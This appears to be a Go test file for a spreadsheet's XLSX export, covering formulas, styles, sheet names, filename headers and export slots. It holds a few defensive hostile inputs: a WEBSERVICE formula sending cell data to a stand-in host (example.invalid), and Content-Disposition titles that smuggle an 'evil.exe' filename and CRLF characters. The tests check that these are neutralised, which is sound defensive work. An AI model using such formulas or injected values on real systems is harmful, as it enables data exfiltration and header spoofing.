package sheet

import (
	"archive/zip"
	"bytes"
	"encoding/json"
	"encoding/xml"
	"errors"
	"io"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"teampages/internal/live"
)

type xCell struct {
	R  string  `xml:"r,attr"`
	T  string  `xml:"t,attr"`
	S  int     `xml:"s,attr"`
	F  *string `xml:"f"`
	V  *string `xml:"v"`
	IS *struct {
		T string `xml:"t"`
	} `xml:"is"`
}

type xSheet struct {
	Pane *struct {
		YSplit string `xml:"ySplit,attr"`
		State  string `xml:"state,attr"`
	} `xml:"sheetViews>sheetView>pane"`
	Cols []struct {
		Min   int     `xml:"min,attr"`
		Max   int     `xml:"max,attr"`
		Width float64 `xml:"width,attr"`
	} `xml:"cols>col"`
	Rows []struct {
		R     int     `xml:"r,attr"`
		Cells []xCell `xml:"c"`
	} `xml:"sheetData>row"`
}

func (s xSheet) cell(t *testing.T, ref string) xCell {
	t.Helper()
	for _, r := range s.Rows {
		for _, c := range r.Cells {
			if c.R == ref {
				return c
			}
		}
	}
	t.Fatalf("no cell %s", ref)
	return xCell{}
}

type xStyles struct {
	NumFmts []struct {
		ID   int    `xml:"numFmtId,attr"`
		Code string `xml:"formatCode,attr"`
	} `xml:"numFmts>numFmt"`
	Fonts []struct {
		B     *struct{} `xml:"b"`
		I     *struct{} `xml:"i"`
		Color *struct {
			RGB string `xml:"rgb,attr"`
		} `xml:"color"`
	} `xml:"fonts>font"`
	Fills []struct {
		Pattern struct {
			Type string `xml:"patternType,attr"`
			Fg   *struct {
				RGB string `xml:"rgb,attr"`
			} `xml:"fgColor"`
		} `xml:"patternFill"`
	} `xml:"fills>fill"`
	Borders []struct{} `xml:"borders>border"`
	XfsBase []struct{} `xml:"cellStyleXfs>xf"`
	Xfs     []struct {
		NumFmt int `xml:"numFmtId,attr"`
		Font   int `xml:"fontId,attr"`
		Fill   int `xml:"fillId,attr"`
		Align  *struct {
			H string `xml:"horizontal,attr"`
		} `xml:"alignment"`
	} `xml:"cellXfs>xf"`
}

func (st xStyles) numFmt(id int) string {
	if id == 49 {
		return "@"
	}
	for _, f := range st.NumFmts {
		if f.ID == id {
			return f.Code
		}
	}
	return ""
}

// patchCell merges extra fields into a cell's record JSON, as a browser edit would.
func patchCell(t *testing.T, recs []live.Record, tabName, a1 string, extra map[string]any) {
	t.Helper()
	g := Load(recs)
	tab, _ := g.TabByName(tabName)
	rowID, colID, err := g.Parse(tab.ID, a1)
	if err != nil {
		t.Fatal(err)
	}
	for i, r := range recs {
		if r.Coll != "rows" || r.ID != rowID {
			continue
		}
		var raw map[string]json.RawMessage
		_ = json.Unmarshal(r.Data, &raw)
		cell := map[string]any{}
		if c, ok := raw[colID]; ok {
			_ = json.Unmarshal(c, &cell)
		}
		for k, v := range extra {
			cell[k] = v
		}
		b, _ := json.Marshal(cell)
		raw[colID] = b
		recs[i].Data, _ = json.Marshal(raw)
		var d map[string]json.RawMessage
		_ = json.Unmarshal(recs[i].Data, &d)
		if err := Validate("rows", rowID, d); err != nil {
			t.Fatalf("patched row refused: %v", err)
		}
		return
	}
	t.Fatalf("row of %s not found", a1)
}

func setRecord(recs []live.Record, coll, id string, fields map[string]any) {
	for i, r := range recs {
		if r.Coll == coll && r.ID == id {
			var m map[string]any
			_ = json.Unmarshal(r.Data, &m)
			for k, v := range fields {
				m[k] = v
			}
			recs[i].Data, _ = json.Marshal(m)
		}
	}
}

func unzipParts(t *testing.T, data []byte) map[string][]byte {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		t.Fatalf("not a zip: %v", err)
	}
	parts := map[string][]byte{}
	for _, f := range zr.File {
		rc, err := f.Open()
		if err != nil {
			t.Fatal(err)
		}
		b, _ := io.ReadAll(rc)
		rc.Close()
		// Every part must be well-formed XML.
		dec := xml.NewDecoder(bytes.NewReader(b))
		for {
			if _, err := dec.Token(); errors.Is(err, io.EOF) {
				break
			} else if err != nil {
				t.Fatalf("%s: bad XML: %v", f.Name, err)
			}
		}
		parts[f.Name] = b
	}
	return parts
}

const longTab = "Chi phí vận hành quý bốn năm hai nghìn" // 39 runes, shares its first 31 with longTab2
const longTab2 = "Chi phí vận hành quý bốn năm hai mươi"

func exportFixture(t *testing.T) []live.Record {
	t.Helper()
	tab1 := DefaultTabName
	recs := expandOK(t, nil,
		A1Op{AddTab: longTab}, A1Op{AddTab: longTab2}, A1Op{AddTab: "Xoá"}, A1Op{DeleteTab: "Xoá"},
		A1Op{Set: "A1", Input: 1000.0, Fmt: map[string]any{"k": "cur", "cur": "VND"}},
		A1Op{Set: "A2", Input: 2.5},
		A1Op{Set: "A3", Input: "=SUM(A1:A2)", Fmt: map[string]any{"k": "num", "d": 2.0}},
		A1Op{Set: "B1", Input: "'=x"},
		A1Op{Set: "B2", Input: "chi phí <&> \"q\""},
		A1Op{Set: "B3", Input: "a\x01b\uFFFE"},
		A1Op{Set: "C1", Input: "=C2"}, A1Op{Set: "C2", Input: "=C1"}, A1Op{Set: "C3", Input: "=C1+1"},
		A1Op{Set: "D1", Input: "=1/0"},
		A1Op{Set: "D2", Input: true},
		A1Op{Set: "D3", Input: 46365.0, Fmt: map[string]any{"k": "date"}},
		A1Op{Set: "D4", Input: 0.125, Fmt: map[string]any{"k": "pct"}},
		A1Op{Set: "D5", Input: "007", Fmt: map[string]any{"k": "text"}},
		A1Op{Set: "E1", Input: `=concat("a","b")`},
		A1Op{Set: "E2", Input: "=sum(A1:A2)"},
		A1Op{Set: "F1", Input: "='" + longTab2 + "'!A1"},
		A1Op{Set: "F2", Input: "=G7"},
		A1Op{Set: "G7", Input: "dời lên"},
		A1Op{Set: "H1", Input: "cột xoá"},
		A1Op{Set: "I1", Input: "=G7&\"!\""},
		A1Op{Tab: longTab2, Set: "A1", Input: 7.0},
		A1Op{DeleteRows: &Span{At: 6}},
		A1Op{DeleteCols: &Span{At: 8}}, // H: its cell stays in the row record until compaction
	)
	patchCell(t, recs, tab1, "A1", map[string]any{"b": true, "i": true, "color": "#112233", "bg": "#FFEEAA", "align": "center"})
	g := Load(recs)
	tab, _ := g.TabByName(tab1)
	colA, _ := g.ColID(tab.ID, 1)
	setRecord(recs, "cols", colA, map[string]any{"w": 120})
	setRecord(recs, "tabs", tab.ID, map[string]any{"frozen": 1})
	return recs
}

func TestExportXLSX(t *testing.T) {
	recs := exportFixture(t)
	var buf bytes.Buffer
	if err := WriteXLSX(&buf, Load(recs), time.Date(2026, 12, 9, 10, 0, 0, 0, time.UTC)); err != nil {
		t.Fatal(err)
	}
	if path := os.Getenv("XLSX_OUT"); path != "" { // for an external check with openpyxl
		if err := os.WriteFile(path, buf.Bytes(), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	parts := unzipParts(t, buf.Bytes())

	ct := string(parts["[Content_Types].xml"])
	for name := range parts {
		if strings.HasSuffix(name, ".rels") || name == "[Content_Types].xml" {
			continue
		}
		if !strings.Contains(ct, `PartName="/`+name+`"`) {
			t.Errorf("content types lack %s", name)
		}
	}
	for _, p := range []string{"_rels/.rels", "xl/workbook.xml", "xl/_rels/workbook.xml.rels", "xl/styles.xml"} {
		if parts[p] == nil {
			t.Errorf("missing part %s", p)
		}
	}

	var wb struct {
		Sheets []struct {
			Name string `xml:"name,attr"`
		} `xml:"sheets>sheet"`
		Calc struct {
			Full string `xml:"fullCalcOnLoad,attr"`
		} `xml:"calcPr"`
	}
	if err := xml.Unmarshal(parts["xl/workbook.xml"], &wb); err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, s := range wb.Sheets {
		names = append(names, s.Name)
	}
	if len(names) != 3 || names[0] != DefaultTabName || names[1] != string([]rune(longTab)[:31]) || len([]rune(names[2])) > 31 || names[2] == names[1] {
		t.Fatalf("sheet names = %q", names)
	}
	if wb.Calc.Full != "1" {
		t.Error("fullCalcOnLoad not set")
	}
	if parts["xl/worksheets/sheet4.xml"] != nil {
		t.Error("gone tab exported")
	}

	var sh xSheet
	if err := xml.Unmarshal(parts["xl/worksheets/sheet1.xml"], &sh); err != nil {
		t.Fatal(err)
	}
	var st xStyles
	if err := xml.Unmarshal(parts["xl/styles.xml"], &st); err != nil {
		t.Fatal(err)
	}
	if len(st.Fills) < 2 || st.Fills[0].Pattern.Type != "none" || st.Fills[1].Pattern.Type != "gray125" {
		t.Error("fills 0 and 1 must be none and gray125")
	}
	if len(st.Fonts) == 0 || len(st.Borders) == 0 || len(st.XfsBase) == 0 || len(st.Xfs) == 0 {
		t.Error("styles lack a default font, border, cellStyleXf or cellXf")
	}

	str := func(c xCell) string {
		if c.IS == nil {
			return ""
		}
		return c.IS.T
	}
	formula := func(ref, f, typ, v string) {
		t.Helper()
		c := sh.cell(t, ref)
		if c.F == nil || *c.F != f || c.T != typ || c.V == nil || *c.V != v {
			t.Errorf("%s = f %v t %q v %v, want f %q t %q v %q", ref, deref(c.F), c.T, deref(c.V), f, typ, v)
		}
	}
	formula("A3", "SUM(A1:A2)", "", "1002.5")
	formula("D1", "1/0", "e", "#DIV/0!")
	formula("E1", `_xlfn.CONCAT("a","b")`, "str", "ab")
	formula("E2", "SUM(A1:A2)", "", "1002.5")
	formula("F1", "'"+names[2]+"'!A1", "", "7")
	formula("F2", "G6", "str", "dời lên")
	formula("H1", `G6&"!"`, "str", "dời lên!") // column H is gone, so I1 is exported as H1
	for _, ref := range []string{"C1", "C2", "C3"} {
		c := sh.cell(t, ref)
		if c.F == nil || c.V != nil || c.T != "" {
			t.Errorf("%s (cycle) = f %v t %q v %v, want formula without cached value", ref, deref(c.F), c.T, deref(c.V))
		}
	}
	if c := sh.cell(t, "B1"); c.F != nil || c.T != "inlineStr" || str(c) != "=x" {
		t.Errorf("B1 = %+v, want the string =x", c)
	}
	if c := sh.cell(t, "B2"); str(c) != `chi phí <&> "q"` {
		t.Errorf("B2 = %q", str(c))
	}
	if c := sh.cell(t, "B3"); str(c) != "ab" {
		t.Errorf("B3 = %q, want control characters stripped", str(c))
	}
	if c := sh.cell(t, "D2"); c.T != "b" || deref(c.V) != `"1"` {
		t.Errorf("D2 = %+v", c)
	}
	if c := sh.cell(t, "A2"); c.T != "" || deref(c.V) != `"2.5"` {
		t.Errorf("A2 = %+v", c)
	}
	if c := sh.cell(t, "G6"); str(c) != "dời lên" {
		t.Errorf("G6 = %q (gone row 6 should shift row 7 up)", str(c))
	}
	for _, r := range sh.Rows {
		for _, c := range r.Cells {
			if str(c) == "cột xoá" || c.R == "G7" {
				t.Errorf("gone row or column exported at %s", c.R)
			}
		}
	}
	// Rows and cells ascend.
	for i, r := range sh.Rows {
		if i > 0 && r.R <= sh.Rows[i-1].R {
			t.Error("rows not ascending")
		}
	}

	xf := func(ref string) (code string, x int) {
		c := sh.cell(t, ref)
		if c.S >= len(st.Xfs) {
			t.Fatalf("%s style %d out of range", ref, c.S)
		}
		return st.numFmt(st.Xfs[c.S].NumFmt), c.S
	}
	for ref, want := range map[string]string{"A1": `#,##0 "₫"`, "A3": "#,##0.00", "D3": "dd/mm/yyyy", "D4": "0.0%", "D5": "@"} {
		if got, _ := xf(ref); got != want {
			t.Errorf("%s format = %q, want %q", ref, got, want)
		}
	}
	_, a1 := xf("A1")
	x := st.Xfs[a1]
	font, fill := st.Fonts[x.Font], st.Fills[x.Fill]
	if font.B == nil || font.I == nil || font.Color == nil || font.Color.RGB != "FF112233" {
		t.Errorf("A1 font = %+v", font)
	}
	if fill.Pattern.Type != "solid" || fill.Pattern.Fg == nil || fill.Pattern.Fg.RGB != "FFFFEEAA" {
		t.Errorf("A1 fill = %+v", fill)
	}
	if x.Align == nil || x.Align.H != "center" {
		t.Error("A1 not centred")
	}
	if len(sh.Cols) != 1 || sh.Cols[0].Min != 1 || sh.Cols[0].Max != 1 || sh.Cols[0].Width < 16 || sh.Cols[0].Width > 17 {
		t.Errorf("cols = %+v, want A about 16.4 wide", sh.Cols)
	}
	if sh.Pane == nil || sh.Pane.YSplit != "1" || sh.Pane.State != "frozen" {
		t.Error("frozen first row not exported")
	}
}

func deref(p *string) string {
	if p == nil {
		return "<nil>"
	}
	return strconv.Quote(*p)
}

// A formula Excel cannot read is written as its cached value, never as a broken formula.
func TestExportUnreadableFormula(t *testing.T) {
	recs := expandOK(t, nil, A1Op{Set: "A1", Input: "=#CYCLE!+1"},
		A1Op{Set: "A2", Input: `="` + strings.Repeat("x", 256) + `"`}, A1Op{Set: "A3", Input: "=SUM (1, 2)"},
		A1Op{Set: "A4", Input: `=WEBSERVICE("http://example.invalid/?q="&A3)`}, A1Op{Set: "A5", Input: `=1+hyperlink("x")`})
	var buf bytes.Buffer
	if err := WriteXLSX(&buf, Load(recs), time.Now()); err != nil {
		t.Fatal(err)
	}
	var sh xSheet
	if err := xml.Unmarshal(unzipParts(t, buf.Bytes())["xl/worksheets/sheet1.xml"], &sh); err != nil {
		t.Fatal(err)
	}
	// A4, A5: functions the engine lacks would run when Excel recalculates.
	for _, ref := range []string{"A1", "A2", "A4", "A5"} {
		if c := sh.cell(t, ref); c.F != nil {
			t.Errorf("%s written as formula %q", ref, *c.F)
		}
	}
	if c := sh.cell(t, "A3"); deref(c.F) != `"SUM(1, 2)"` {
		t.Errorf("A3 formula = %s, want no space before (", deref(c.F))
	}
}

func TestContentDisposition(t *testing.T) {
	for title, want := range map[string]string{
		"Chi phí Q4":                     `attachment; filename="Chi ph Q4.xlsx"; filename*=UTF-8''Chi%20ph%C3%AD%20Q4.xlsx`,
		`a"b\c` + "\r\n":                 `attachment; filename="abc.xlsx"; filename*=UTF-8''a%22b%5Cc%0D%0A.xlsx`,
		"":                               `attachment; filename="export.xlsx"; filename*=UTF-8''export.xlsx`,
		"(x);'y'":                        `attachment; filename="(x)'y'.xlsx"; filename*=UTF-8''%28x%29%3B%27y%27.xlsx`,
		"a; filename*=UTF-8''evil.exe,b": `attachment; filename="a filename*=UTF-8''evil.exeb.xlsx"; filename*=UTF-8''a%3B%20filename%2A%3DUTF-8%27%27evil.exe%2Cb.xlsx`,
	} {
		if got := ContentDisposition(title, "xlsx"); got != want {
			t.Errorf("%q: got %s\nwant %s", title, got, want)
		}
	}
	for title, want := range map[string]string{
		"":            `attachment; filename="export.pdf"; filename*=UTF-8''export.pdf`,
		"Ảnh":         `attachment; filename="nh.png"; filename*=UTF-8''%E1%BA%A2nh.png`,
		"ẢỂ":          `attachment; filename="export.pdf"; filename*=UTF-8''%E1%BA%A2%E1%BB%82.pdf`,
		"a\"b/c\n":    `attachment; filename="abc.pdf"; filename*=UTF-8''a%22b%2Fc%0A.pdf`,
		"Báo cáo quý": `attachment; filename="Bo co qu.pdf"; filename*=UTF-8''B%C3%A1o%20c%C3%A1o%20qu%C3%BD.pdf`,
	} {
		ext := "pdf"
		if title == "Ảnh" {
			ext = "png"
		}
		if got := ContentDisposition(title, ext); got != want {
			t.Errorf("%q: got %s\nwant %s", title, got, want)
		}
	}
}

// A stored ";" separator (raw ops may carry one) is written as "," for Excel.
func TestExportSemicolonSeparator(t *testing.T) {
	recs := expandOK(t, nil, A1Op{Set: "A2", Input: 1.0})
	g := Load(recs)
	tab := g.Tabs()[0].ID
	r2, a, _ := g.Parse(tab, "A2")
	r1, _, _ := g.Parse(tab, "A1")
	tok := "{r:" + r2 + ",c:" + a + "}"
	cell, _ := json.Marshal(map[string]any{"in": "=SUM(" + tok + ";" + tok + ")"})
	for i, r := range recs {
		if r.Coll == "rows" && r.ID == r1 {
			var m map[string]json.RawMessage
			_ = json.Unmarshal(r.Data, &m)
			m[a] = cell
			recs[i].Data, _ = json.Marshal(m)
		}
	}
	var buf bytes.Buffer
	if err := WriteXLSX(&buf, Load(recs), time.Now()); err != nil {
		t.Fatal(err)
	}
	var sh xSheet
	if err := xml.Unmarshal(unzipParts(t, buf.Bytes())["xl/worksheets/sheet1.xml"], &sh); err != nil {
		t.Fatal(err)
	}
	if c := sh.cell(t, "A1"); deref(c.F) != `"SUM(A2,A2)"` || deref(c.V) != `"2"` {
		t.Errorf("A1 = f %s v %s, want SUM(A2,A2) cached 2", deref(c.F), deref(c.V))
	}
}

// Quoted tab names double an inner "'" both ways (Validate forbids it today; this keeps the grammar sound).
func TestA1QuotedTabName(t *testing.T) {
	recs := expandOK(t, nil, A1Op{AddTab: "ON"}, A1Op{Set: "A1", Input: "='ON'!B2"})
	g := Load(recs)
	on, _ := g.TabByName("ON")
	setRecord(recs, "tabs", on.ID, map[string]any{"name": "O'Neil"})
	g = Load(recs)
	home := g.Tabs()[0].ID
	a1 := inputString(t, g, home, "A1")
	if a1 != "='O''Neil'!B2" {
		t.Fatalf("A1 form = %q", a1)
	}
	r, c, _ := g.Parse(home, "A1")
	if id, err := ToIDForm(g, home, a1); err != nil || id != g.inputs[r][c] {
		t.Errorf("round trip = %q, %v; want %q", id, err, g.inputs[r][c])
	}
}

func TestExportSlots(t *testing.T) {
	old := exportWait
	exportWait = 20 * time.Millisecond
	defer func() { exportWait = old }()
	var releases []func()
	for range cap(exportSlots) {
		rel, err := acquireExport(t.Context())
		if err != nil {
			t.Fatal(err)
		}
		releases = append(releases, rel)
	}
	if _, err := acquireExport(t.Context()); !errors.Is(err, ErrBusy) {
		t.Fatalf("full: err = %v, want ErrBusy", err)
	}
	releases[0]()
	rel, err := acquireExport(t.Context())
	if err != nil {
		t.Fatalf("after release: %v", err)
	}
	rel()
	for _, r := range releases[1:] {
		r()
	}
}

// sheet_read has its own slots: a full read pool refuses reads, not exports.
func TestReadSlots(t *testing.T) {
	old := exportWait
	exportWait = 20 * time.Millisecond
	defer func() { exportWait = old }()
	var releases []func()
	for range cap(readSlots) {
		rel, err := AcquireRead(t.Context())
		if err != nil {
			t.Fatal(err)
		}
		releases = append(releases, rel)
	}
	if _, err := AcquireRead(t.Context()); !errors.Is(err, ErrReadBusy) {
		t.Fatalf("full: err = %v, want ErrReadBusy", err)
	}
	rel, err := acquireExport(t.Context())
	if err != nil {
		t.Fatalf("export while reads are full: %v", err)
	}
	rel()
	for _, r := range releases {
		r()
	}
}
